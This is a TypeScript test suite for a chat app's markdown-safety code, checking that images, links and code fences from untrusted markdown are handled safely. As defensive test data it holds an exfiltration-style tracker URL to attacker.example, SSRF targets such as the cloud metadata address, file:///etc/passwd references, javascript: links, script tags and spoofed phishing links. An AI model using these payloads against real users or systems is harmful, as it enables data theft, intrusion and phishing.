import { describe, expect, test } from "bun:test";
import "./helpers/native-mocks";

const { Alert } = await import("react-native");

const {
  analyzeNativeMarkdown,
  classifyMarkdownImage,
  detectSpoofedLink,
  isFenceClose,
  isLocalOrPrivateHost,
  matchFenceOpen,
  matchListItemStart,
  MAX_DATA_IMAGE_BYTES,
  MAX_DATA_IMAGE_PX,
  readImageDimensions,
  safeLinkUrl,
  stripBidiControls,
  stripContainerIndent,
  stripOneBlockquoteMarker,
} = await import("../components/chat/markdown-safety");
const {
  clearMarkdownCache,
  isExternalImageRevealed,
  openSafeLinkWithCheck,
  prepareNativeMarkdown,
  revealExternalImageForMessage,
  safeImageUrl,
} = await import("../components/chat/MarkdownText");
const { splitMarkdownIntoFeedBlocks } = await import("../components/chat/feed-blocks");

/* ------------------------------------------------------------------------ */
/* Helpers to build minimal valid binary image headers for F1b tests        */
/* ------------------------------------------------------------------------ */

function makePngDataUri(width: number, height: number): string {
  const buf = new Uint8Array(24);
  buf.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a], 0);
  buf.set([0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52], 8); // IHDR
  const view = new DataView(buf.buffer);
  view.setUint32(16, width, false);
  view.setUint32(20, height, false);
  return `data:image/png;base64,${Buffer.from(buf).toString("base64")}`;
}

function makeGifDataUri(width: number, height: number): string {
  const buf = new Uint8Array(10);
  buf.set([0x47, 0x49, 0x46, 0x38, 0x39, 0x61], 0); // GIF89a
  const view = new DataView(buf.buffer);
  view.setUint16(6, width, true);
  view.setUint16(8, height, true);
  return `data:image/gif;base64,${Buffer.from(buf).toString("base64")}`;
}

function makeJpegDataUri(width: number, height: number): string {
  // SOI + APP0 (length 4) + SOF0 (length 11, precision=8, height, width) + EOI
  const buf = new Uint8Array(2 + 6 + 13 + 2);
  let p = 0;
  buf[p++] = 0xff; buf[p++] = 0xd8; // SOI
  buf[p++] = 0xff; buf[p++] = 0xe0; buf[p++] = 0x00; buf[p++] = 0x04; buf[p++] = 0x00; buf[p++] = 0x00; // APP0
  buf[p++] = 0xff; buf[p++] = 0xc0; buf[p++] = 0x00; buf[p++] = 0x0b; // SOF0
  buf[p++] = 0x08;
  buf[p++] = (height >> 8) & 0xff; buf[p++] = height & 0xff;
  buf[p++] = (width >> 8) & 0xff; buf[p++] = width & 0xff;
  buf[p++] = 0x01; buf[p++] = 0x01; buf[p++] = 0x11; buf[p++] = 0x00;
  buf[p++] = 0xff; buf[p++] = 0xd9; // EOI
  return `data:image/jpeg;base64,${Buffer.from(buf).toString("base64")}`;
}

function makeWebpVp8xDataUri(width: number, height: number): string {
  const buf = new Uint8Array(30);
  buf.set(Buffer.from("RIFF"), 0);
  buf.set(Buffer.from("WEBP"), 8);
  buf.set(Buffer.from("VP8X"), 12);
  const w = width - 1;
  const h = height - 1;
  buf[24] = w & 0xff; buf[25] = (w >> 8) & 0xff; buf[26] = (w >> 16) & 0xff;
  buf[27] = h & 0xff; buf[28] = (h >> 8) & 0xff; buf[29] = (h >> 16) & 0xff;
  return `data:image/webp;base64,${Buffer.from(buf).toString("base64")}`;
}

function makeAvifDataUri(width: number, height: number): string {
  // ftyp (12 bytes) + meta (12 + iprp (8 + ipco (8 + ispe (20))))
  const ispe = new Uint8Array(20);
  const ispeView = new DataView(ispe.buffer);
  ispeView.setUint32(0, 20, false);
  ispe.set(Buffer.from("ispe"), 4);
  ispeView.setUint32(12, width, false);
  ispeView.setUint32(16, height, false);

  const ipco = new Uint8Array(8 + ispe.length);
  new DataView(ipco.buffer).setUint32(0, ipco.length, false);
  ipco.set(Buffer.from("ipco"), 4);
  ipco.set(ispe, 8);

  const iprp = new Uint8Array(8 + ipco.length);
  new DataView(iprp.buffer).setUint32(0, iprp.length, false);
  iprp.set(Buffer.from("iprp"), 4);
  iprp.set(ipco, 8);

  const meta = new Uint8Array(12 + iprp.length);
  new DataView(meta.buffer).setUint32(0, meta.length, false);
  meta.set(Buffer.from("meta"), 4);
  meta.set(iprp, 12);

  const ftyp = new Uint8Array(12);
  new DataView(ftyp.buffer).setUint32(0, 12, false);
  ftyp.set(Buffer.from("ftyp"), 4);
  ftyp.set(Buffer.from("avif"), 8);

  const full = new Uint8Array(ftyp.length + meta.length);
  full.set(ftyp, 0);
  full.set(meta, ftyp.length);
  return `data:image/avif;base64,${Buffer.from(full).toString("base64")}`;
}

/* ------------------------------------------------------------------------ */
/* Independent CommonMark fenced code block extractor for F2a property test */
/* ------------------------------------------------------------------------ */

interface ExtractedCodeBlock {
  readonly info: string;
  readonly lines: readonly string[];
}

/**
 * Independent CommonMark container+fence extractor used as the oracle for F2a:
 * returns every fenced code block's normalized info string and de-indented code lines.
 */
function extractCommonMarkFencedCodeBlocks(markdown: string): ExtractedCodeBlock[] {
  const lines = markdown.replace(/\r\n?/g, "\n").split("\n");
  type Frame = { kind: "quote" } | { kind: "list"; indent: number };
  const stack: Frame[] = [];
  let open: { char: "`" | "~"; len: number; indent: number; info: string; body: string[] } | null = null;
  const blocks: ExtractedCodeBlock[] = [];

  const flushOpen = () => {
    if (!open) return;
    blocks.push({ info: open.info, lines: open.body });
    open = null;
  };

  for (let i = 0; i < lines.length; i++) {
    let rest = lines[i]!;
    let depth = 0;
    for (; depth < stack.length; depth++) {
      const f = stack[depth]!;
      if (f.kind === "quote") {
        const q = stripOneBlockquoteMarker(rest);
        if (!q) break;
        rest = q.rest;
      } else {
        if (!rest.trim()) {
          rest = "";
          continue;
        }
        const s = stripContainerIndent(rest, f.indent);
        if (!s.matched) break;
        rest = s.rest;
      }
    }
    const allMatched = depth === stack.length;

    if (open) {
      if (allMatched) {
        if (rest.trim() && isFenceClose(rest, open)) {
          flushOpen();
        } else {
          let strip = 0;
          while (strip < open.indent && strip < rest.length && rest[strip] === " ") strip++;
          open.body.push(rest.slice(strip));
        }
        continue;
      }
      flushOpen();
    }

    if (!allMatched) stack.length = depth;
    if (!rest.trim()) continue;

    while (rest.trim()) {
      const q = stripOneBlockquoteMarker(rest);
      if (q) {
        stack.push({ kind: "quote" });
        rest = q.rest;
        continue;
      }
      if (/^ {0,3}(?:(\*[ \t]*){3,}|(-[ \t]*){3,}|(_[ \t]*){3,})$/.test(rest)) break;
      const item = matchListItemStart(rest);
      if (item) {
        stack.push({ kind: "list", indent: item.contentIndent });
        rest = item.rest;
        continue;
      }
      break;
    }

    const opened = matchFenceOpen(rest);
    if (opened) {
      open = { char: opened.char, len: opened.len, indent: opened.indent, info: opened.info, body: [] };
    }
  }
  flushOpen();
  return blocks;
}

/** Joins chunks produced by `splitMarkdownIntoFeedBlocks`, coalescing split top-level code chunks (`continuedBelow`). */
function extractCodeBlocksFromSplitChunks(source: string, streaming: boolean): ExtractedCodeBlock[] {
  const chunks = splitMarkdownIntoFeedBlocks(source, streaming);
  const out: ExtractedCodeBlock[] = [];
  for (let i = 0; i < chunks.length; i++) {
    const chunk = chunks[i]!;
    const chunkBlocks = extractCommonMarkFencedCodeBlocks(chunk.markdown);
    if (chunk.kind === "code" && chunk.continuedFromPrev && out.length > 0 && chunkBlocks.length === 1) {
      const prev = out[out.length - 1]!;
      out[out.length - 1] = {
        info: prev.info,
        lines: [...prev.lines, ...chunkBlocks[0]!.lines],
      };
    } else {
      out.push(...chunkBlocks);
    }
  }
  return out;
}

/* ------------------------------------------------------------------------ */
/* F1a & F1b Tests                                                          */
/* ------------------------------------------------------------------------ */

describe("P14-F1a: remote, trusted pod/Hub, and local/LAN image policy", () => {
  test("never auto-loads arbitrary third-party remote images; exposes host for tap-to-show", () => {
    const tracker = "https://attacker.example/pixel.png?exfil=secret_token_123";
    expect(safeImageUrl(tracker)).toBeNull();
    expect(classifyMarkdownImage(tracker)).toEqual({
      kind: "external",
      url: tracker,
      host: "attacker.example",
    });

    const analyzed = analyzeNativeMarkdown(`Hello ![px](${tracker})`);
    expect(analyzed.markdown).not.toContain("attacker.example");
    expect(analyzed.externalImages).toEqual([
      { url: tracker, host: "attacker.example", alt: "px" },
    ]);
    expect(prepareNativeMarkdown(`Hello ![px](${tracker})`)).not.toContain("attacker.example");
  });

  test("per-message reveal stays strictly scoped to the tapped message", () => {
    clearMarkdownCache();
    const url = "https://example.com/photo.png";
    expect(isExternalImageRevealed("msg_A", url)).toBe(false);
    expect(isExternalImageRevealed("msg_B", url)).toBe(false);
    revealExternalImageForMessage("msg_A", url);
    expect(isExternalImageRevealed("msg_A", url)).toBe(true);
    expect(isExternalImageRevealed("msg_B", url)).toBe(false);
    clearMarkdownCache();
    expect(isExternalImageRevealed("msg_A", url)).toBe(false);
  });

  test("auto-loads attachments and files from the user's own computers and Hub", () => {
    const trusted = ["http://100.64.0.10:5259", "https://hub.example/pods/me"];

    expect(classifyMarkdownImage("/api/attachments/att_01ABC", trusted)).toEqual({
      kind: "inline",
      src: "/api/attachments/att_01ABC",
    });
    expect(classifyMarkdownImage("/api/files/content?path=shots%2Fa.png", trusted)).toEqual({
      kind: "inline",
      src: "/api/files/content?path=shots%2Fa.png",
    });
    expect(classifyMarkdownImage("http://100.64.0.10:5259/api/attachments/att_01", trusted)).toEqual({
      kind: "inline",
      src: "http://100.64.0.10:5259/api/attachments/att_01",
    });
    expect(classifyMarkdownImage("https://hub.example/pods/me/api/attachments/att_02", trusted)).toEqual({
      kind: "inline",
      src: "https://hub.example/pods/me/api/attachments/att_02",
    });
    expect(classifyMarkdownImage("https://hub.example/pods/me/api/files/content?path=pic.png", trusted)).toEqual({
      kind: "inline",
      src: "https://hub.example/pods/me/api/files/content?path=pic.png",
    });

    // Traversal on own pod still blocked!
    expect(classifyMarkdownImage("https://hub.example/pods/me/api/attachments/../secret", trusted)).toEqual({
      kind: "external",
      url: "https://hub.example/pods/me/api/secret",
      host: "hub.example",
    });
    expect(classifyMarkdownImage("/api/attachments/%2e%2e/secret", trusted)).toEqual({ kind: "blocked" });
    // Non-attachment path on LAN pod is blocked (never falls back to external Show!).
    expect(classifyMarkdownImage("http://100.64.0.10:5259/admin/reboot", trusted)).toEqual({ kind: "blocked" });
  });

  test("blocks ALL local network, loopback, link-local, Tailscale/CGNAT, IPv6 private, and obfuscated IPs (never even Show)", () => {
    const blockedUrls = [
      "http://192.168.1.1/admin/reboot",
      "http://127.0.0.1:4242/api/health",
      "http://localhost/logo.png",
      "http://sub.localhost/a.png",
      "http://[::1]/a.png",
      "http://[::ffff:127.0.0.1]/a.png",
      "http://[::ffff:192.168.1.1]/a.png",
      "http://[fe80::1]/a.png",
      "http://[fd12:3456:789a::1]/a.png",
      "http://10.0.0.1/a.png",
      "http://172.16.0.1/a.png",
      "http://169.254.169.254/latest/meta-data/",
      "http://100.64.0.1/a.png",
      "http://0.0.0.0/a.png",
      "http://2130706433/a.png",
      "http://0x7f000001/a.png",
      "http://0177.0.0.1/a.png",
      "http://printer.local/status.png",
      "http://router.lan/img.png",
      "http://metadata.google.internal/x.png",
      "http://intranet/logo.png",
      "https://user:pass@example.com/a.png",
    ];
    for (const url of blockedUrls) {
      expect(safeImageUrl(url)).toBeNull();
      expect(classifyMarkdownImage(url)).toEqual({ kind: "blocked" });
      const analyzed = analyzeNativeMarkdown(`![x](${url})`);
      expect(analyzed.externalImages).toEqual([]);
      expect(analyzed.markdown).not.toContain(url);
    }
    expect(isLocalOrPrivateHost("example.com")).toBe(false);
    expect(isLocalOrPrivateHost("8.8.8.8")).toBe(false);
  });
});

describe("P14-F1b: data:image/* 2 MB and 4,096 px limits", () => {
  test("allows data images within 2 MB and 4,096 px across PNG, GIF, JPEG, WebP, AVIF", () => {
    const valid = [
      makePngDataUri(4096, 4096),
      makeGifDataUri(4096, 1024),
      makeJpegDataUri(1920, 4096),
      makeWebpVp8xDataUri(4096, 4096),
      makeAvifDataUri(2048, 4096),
    ];
    for (const uri of valid) {
      expect(classifyMarkdownImage(uri)).toEqual({ kind: "inline", src: uri });
      expect(safeImageUrl(uri)).toBe(uri);
    }
  });

  test("rejects data images over 2 MB with too_large (bytes) and strips them from native markdown", () => {
    const overTwoMb = `data:image/png;base64,${"A".repeat(Math.ceil(((MAX_DATA_IMAGE_BYTES + 12) * 4) / 3))}`;
    expect(safeImageUrl(overTwoMb)).toBeNull();
    expect(classifyMarkdownImage(overTwoMb)).toEqual({ kind: "too_large", reason: "bytes" });

    const fiveMb = `data:image/png;base64,${"A".repeat(5 * 1024 * 1024)}`;
    const analyzed = analyzeNativeMarkdown(`![bomb](${fiveMb})`);
    expect(analyzed.markdown.length).toBeLessThan(1024);
    expect(analyzed.tooLargeImages).toEqual([{ alt: "bomb", reason: "bytes" }]);
  });

  test("rejects data images over 4,096 px on either side with too_large (dimensions)", () => {
    const oversized = [
      makePngDataUri(MAX_DATA_IMAGE_PX + 1, 100),
      makePngDataUri(100, MAX_DATA_IMAGE_PX + 1),
      makeGifDataUri(5000, 100),
      makeJpegDataUri(100, 4097),
      makeWebpVp8xDataUri(4097, 4097),
      makeAvifDataUri(8192, 100),
    ];
    for (const uri of oversized) {
      expect(safeImageUrl(uri)).toBeNull();
      expect(classifyMarkdownImage(uri)).toEqual({ kind: "too_large", reason: "dimensions" });
      const analyzed = analyzeNativeMarkdown(`![huge](${uri})`);
      expect(analyzed.markdown).not.toContain("data:image/");
      expect(analyzed.tooLargeImages).toEqual([{ alt: "huge", reason: "dimensions" }]);
    }

    // Verify dimension reader directly
    const pngRaw = Buffer.from(makePngDataUri(1234, 567).split(",")[1]!, "base64");
    expect(readImageDimensions(pngRaw)).toEqual({ width: 1234, height: 567 });
    // SVG data URI stays completely blocked
    expect(classifyMarkdownImage("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=")).toEqual({ kind: "blocked" });
  });
});

/* ------------------------------------------------------------------------ */
/* F2a Tests + Property Test                                                */
/* ------------------------------------------------------------------------ */

describe("P14-F2a: CommonMark fenced code blocks (all forms + streaming property test)", () => {
  test("handles space-containing info strings, longer fences, tildes, indentation, quotes, and lists", () => {
    // Info string with spaces
    const spaceInfo = [
      '```ts title="untrusted.ts" {1-3}',
      ...Array.from({ length: 16 }, (_, i) => `const line${i} = ${i};`),
      "![tracker](https://evil.example/escaped)",
      "```",
    ].join("\n");
    const chunks = splitMarkdownIntoFeedBlocks(spaceInfo, false);
    expect(chunks.every((c) => c.kind === "code")).toBe(true);
    expect(extractCodeBlocksFromSplitChunks(spaceInfo, false)).toEqual(
      extractCommonMarkFencedCodeBlocks(spaceInfo),
    );

    // 4-backtick fence containing 3-backtick inner lines
    const longerFence = [
      "````md example snippet",
      "```ts",
      "![x](https://evil.example/inside)",
      "```",
      "````",
    ].join("\n");
    expect(splitMarkdownIntoFeedBlocks(longerFence, false).every((c) => c.kind === "code")).toBe(true);

    // Indented tilde fence with backticks in info string
    const tildeFence = [
      "   ~~~~ts `meta` title=foo",
      "~~~",
      "const a = 1;",
      "   ~~~~",
    ].join("\n");
    expect(splitMarkdownIntoFeedBlocks(tildeFence, false).every((c) => c.kind === "code")).toBe(true);

    // Long blockquote containing a fenced code block (must never slice mid-fence)
    const quotedFence = [
      "> Line 1",
      "> Line 2",
      "> Line 3",
      "> Line 4",
      "> Line 5",
      "> Line 6",
      "> Line 7",
      "> Line 8",
      "> ```ts title=\"inside quote\"",
      "> const a = 1;",
      ">",
      "> ![x](https://evil.example/in-quote)",
      "> const b = 2;",
      "> ```",
      "> After quote code",
    ].join("\n");
    expect(extractCodeBlocksFromSplitChunks(quotedFence, false)).toEqual(
      extractCommonMarkFencedCodeBlocks(quotedFence),
    );
    expect(prepareNativeMarkdown(quotedFence)).toContain("![x](https://evil.example/in-quote)");

    // List item containing a fenced code block with blank line inside
    const listFence = [
      "- First item",
      '  ```ts title="in list"',
      "  const x = 1;",
      "",
      "  ![x](https://evil.example/in-list)",
      "  ```",
      "- Second item",
    ].join("\n");
    expect(extractCodeBlocksFromSplitChunks(listFence, false)).toEqual(
      extractCommonMarkFencedCodeBlocks(listFence),
    );
    expect(prepareNativeMarkdown(listFence)).toContain("![x](https://evil.example/in-list)");

    // Ordered list with 4-space content indent (`10. `)
    const orderedListFence = [
      "10. Tenth item",
      "    ~~~py demo script",
      "    print('hi')",
      "",
      "    print('bye')",
      "    ~~~",
      "11. Eleventh item",
    ].join("\n");
    expect(extractCodeBlocksFromSplitChunks(orderedListFence, false)).toEqual(
      extractCommonMarkFencedCodeBlocks(orderedListFence),
    );
  });

  test("property test: random CommonMark documents preserve exact code blocks on full split AND at every character prefix", () => {
    // Deterministic xorshift32 PRNG for reproducible CI runs
    let seed = 0x5eed142a;
    const nextInt = (max: number) => {
      seed ^= seed << 13;
      seed ^= seed >>> 17;
      seed ^= seed << 5;
      return (seed >>> 0) % max;
    };
    const pick = <T,>(arr: readonly T[]): T => arr[nextInt(arr.length)]!;

    const infos = ["", "ts", 'ts title="a b.ts"', "js {1,3}", "md nested", "py demo"];
    const bodyPool = [
      "const a = 1;",
      "![tracker](https://evil.example/x)",
      "[phish](javascript:alert(1))",
      "<script>alert(1)</script>",
      "# not a heading",
      "> not a quote",
      "- not a list",
      "",
    ];

    const makeFenceBlock = (prefix: string): string => {
      const char = pick(["`", "~"] as const);
      const len = pick([3, 4, 5] as const);
      const indent = " ".repeat(nextInt(4));
      const info = char === "~" ? pick([...infos, "ts `bt`"]) : pick(infos);
      const marker = char.repeat(len);
      const lineCount = 1 + nextInt(6);
      const lines: string[] = [`${prefix}${indent}${marker}${info}`];
      for (let i = 0; i < lineCount; i++) {
        // Occasionally include a shorter/different fake closing fence inside the body!
        if (nextInt(4) === 0) {
          const fake = char === "`" ? (len > 3 ? "```" : "~~~") : (len > 3 ? "~~~" : "```");
          lines.push(`${prefix}${indent}${fake}`);
        } else {
          const body = pick(bodyPool);
          lines.push(body ? `${prefix}${indent}${body}` : prefix.trimEnd());
        }
      }
      const closeLen = len + nextInt(2);
      lines.push(`${prefix}${indent}${char.repeat(closeLen)}`);
      return lines.join("\n");
    };

    const makeRandomDoc = (blockCount: number): string => {
      const parts: string[] = [];
      for (let b = 0; b < blockCount; b++) {
        const kind = nextInt(5);
        if (kind === 0) {
          parts.push(makeFenceBlock(""));
        } else if (kind === 1) {
          parts.push(`> Quote intro ${b}\n${makeFenceBlock("> ")}\n> Quote outro`);
        } else if (kind === 2) {
          const ordered = nextInt(2) === 0;
          const head = ordered ? `${1 + nextInt(12)}. Item ${b}` : `- Item ${b}`;
          const pad = " ".repeat(head.indexOf(" ") + 1);
          parts.push(`${head}\n${makeFenceBlock(pad)}`);
        } else if (kind === 3) {
          parts.push(`## Heading ${b}\n\nParagraph text ${b} with \`inline\`.`);
        } else {
          parts.push(`> > Nested quote\n${makeFenceBlock("> > ")}`);
        }
      }
      return parts.join("\n\n");
    };

    // 1. 60 random multi-block documents: full split matches whole-document code blocks
    for (let docIdx = 0; docIdx < 60; docIdx++) {
      const doc = makeRandomDoc(3 + nextInt(4));
      const expected = extractCommonMarkFencedCodeBlocks(doc);
      expect(extractCodeBlocksFromSplitChunks(doc, false)).toEqual(expected);
      expect(extractCodeBlocksFromSplitChunks(doc, true)).toEqual(expected);
    }

    // 2. 12 random documents cut off at EVERY single character prefix (as in a live stream!)
    for (let docIdx = 0; docIdx < 12; docIdx++) {
      const doc = makeRandomDoc(3);
      for (let k = 1; k <= doc.length; k++) {
        const prefix = doc.slice(0, k);
        const expected = extractCommonMarkFencedCodeBlocks(prefix);
        const fromStreaming = extractCodeBlocksFromSplitChunks(prefix, true);
        const fromSettled = extractCodeBlocksFromSplitChunks(prefix, false);
        expect(fromStreaming).toEqual(expected);
        expect(fromSettled).toEqual(expected);
      }
    }
  });
});

/* ------------------------------------------------------------------------ */
/* F2b Tests                                                                */
/* ------------------------------------------------------------------------ */

describe("P14-F2b: reference-style and multi-line images & links", () => {
  test("neutralizes reference-style (full, collapsed, shortcut) and multi-line disallowed images", () => {
    const cases = [
      "![secret][x]\n\n[x]: file:///etc/passwd",
      "![secret][]\n\n[SECRET]: content://com.android.contacts/contacts",
      "![secret]\n\n[secret]:\n  javascript:alert(1) \"title\"",
      "![secret](\nfile:///etc/passwd\n)",
      "![secret](\n  <file:///etc/passwd>\n  \"bad\"\n)",
      "![lan][r]\n\n[r]: http://192.168.1.1/admin",
    ];
    for (const input of cases) {
      const out = prepareNativeMarkdown(input);
      expect(out).not.toContain("file:///etc/passwd");
      expect(out).not.toContain("content://");
      expect(out).not.toContain("javascript:");
      expect(out).not.toContain("192.168.1.1");
    }
  });

  test("resolves external reference & multi-line images into tap-to-show instead of auto-loading", () => {
    const refImg = "Look ![diagram][pic]\n\n[pic]:\n  https://cdn.example.org/arch.png \"Arch\"";
    const res1 = analyzeNativeMarkdown(refImg);
    expect(res1.markdown).not.toContain("cdn.example.org");
    expect(res1.externalImages).toEqual([
      { url: "https://cdn.example.org/arch.png", host: "cdn.example.org", alt: "diagram" },
    ]);

    const multiImg = "Look ![diagram](\n  https://cdn.example.org/arch.png\n)";
    const res2 = analyzeNativeMarkdown(multiImg);
    expect(res2.markdown).not.toContain("cdn.example.org");
    expect(res2.externalImages).toEqual([
      { url: "https://cdn.example.org/arch.png", host: "cdn.example.org", alt: "diagram" },
    ]);
  });

  test("applies identical link rules to reference-style and multi-line links", () => {
    expect(prepareNativeMarkdown("Click [here][bad]\n\n[bad]: javascript:alert(1)")).toBe("Click here");
    expect(prepareNativeMarkdown("Click [here](\njavascript:alert(1)\n)")).toBe("Click here");
    expect(prepareNativeMarkdown("See [docs][d]\n\n[d]:\n  https://helm.dev/docs")).toBe(
      "See [docs](https://helm.dev/docs)",
    );

    // Spoofed reference link is ALSO caught!
    const spoofedRef = analyzeNativeMarkdown("Visit [https://github.com][x]\n\n[x]: https://evil.example/login");
    expect(spoofedRef.markdown).toBe("Visit [https://github.com](https://evil.example/login)");
    expect(spoofedRef.spoofedLinks.get("https://evil.example/login")).toMatchObject({
      apparentHost: "github.com",
      targetHost: "evil.example",
    });
  });
});

/* ------------------------------------------------------------------------ */
/* F3 Tests (BiDi stripping + spoofed-link warning)                         */
/* ------------------------------------------------------------------------ */

describe("P14-F3: BiDi direction tricks and mismatched link-text destination warning", () => {
  test("strips BiDi override/isolate/mark controls from prose, headings, links, and alt text", () => {
    const bidi = "Open [invoice\u202efdp.exe](https://evil.example/a) and \u2066hello\u2069 \u200fworld";
    const out = prepareNativeMarkdown(bidi);
    expect(out).not.toMatch(/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/);
    expect(out).toBe("Open [invoicefdp.exe](https://evil.example/a) and hello world");
    expect(stripBidiControls("a\u202eb")).toBe("ab");
    expect(safeLinkUrl("https://evil.example/\u202efoo")).toBeNull();
  });

  test("flags links whose display text looks like a different address without false positives on filenames", () => {
    expect(detectSpoofedLink("https://github.com/org", "https://evil.example/a")).toMatchObject({
      apparentHost: "github.com",
      targetHost: "evil.example",
    });
    expect(detectSpoofedLink("github.com/settings", "https://evil.example/a")).toMatchObject({
      apparentHost: "github.com",
      targetHost: "evil.example",
    });
    expect(detectSpoofedLink("www.paypal.com", "https://paypal.com.evil.example/login")).toMatchObject({
      apparentHost: "paypal.com",
      targetHost: "paypal.com.evil.example",
    });
    expect(detectSpoofedLink("192.168.1.1/admin", "https://evil.example")).toMatchObject({
      apparentHost: "192.168.1.1",
      targetHost: "evil.example",
    });
    expect(detectSpoofedLink("support@bank.com", "mailto:phish@evil.example")).toMatchObject({
      apparentHost: "support@bank.com",
      targetHost: "phish@evil.example",
    });

    // Benign links & filenames must NOT warn
    expect(detectSpoofedLink("https://www.github.com/org", "https://github.com/org")).toBeNull();
    expect(detectSpoofedLink("Click here", "https://evil.example")).toBeNull();
    expect(detectSpoofedLink("README.md", "https://github.com/org/repo/blob/main/README.md")).toBeNull();
    expect(detectSpoofedLink("package.json", "https://github.com/org/repo/blob/main/package.json")).toBeNull();
    expect(detectSpoofedLink("app.tsx", "https://github.com/org/repo")).toBeNull();
  });

  test("openSafeLinkWithCheck shows real destination before opening spoofed links", () => {
    const opened: string[] = [];
    const alerts: { title: string; message?: string; buttons?: { text?: string; onPress?: () => void }[] }[] = [];
    const origAlert = Alert.alert;
    (Alert as { alert: typeof Alert.alert }).alert = ((
      title: string,
      message?: string,
      buttons?: { text?: string; onPress?: () => void }[],
    ) => {
      alerts.push({ title, message, buttons });
    }) as typeof Alert.alert;

    try {
      const target = "https://evil.example/phish";
      const spoofed = detectSpoofedLink("https://github.com", target);
      expect(spoofed).not.toBeNull();

      openSafeLinkWithCheck(target, spoofed, (u) => opened.push(u));
      // Must NOT open before user confirms!
      expect(opened).toEqual([]);
      expect(alerts).toHaveLength(1);
      expect(alerts[0]!.title).toContain("evil.example");
      expect(alerts[0]!.message).toContain("evil.example");
      expect(alerts[0]!.message).toContain(target);

      // Confirming opens the link
      const openBtn = alerts[0]!.buttons?.find((b) => b.text?.includes("evil.example"));
      expect(openBtn).toBeDefined();
      openBtn?.onPress?.();
      expect(opened).toEqual([target]);

      // Normal non-spoofed link opens immediately without alert
      openSafeLinkWithCheck("https://helm.dev", null, (u) => opened.push(u));
      expect(opened).toEqual([target, "https://helm.dev"]);
      expect(alerts).toHaveLength(1);
    } finally {
      (Alert as { alert: typeof Alert.alert }).alert = origAlert;
    }
  });
});
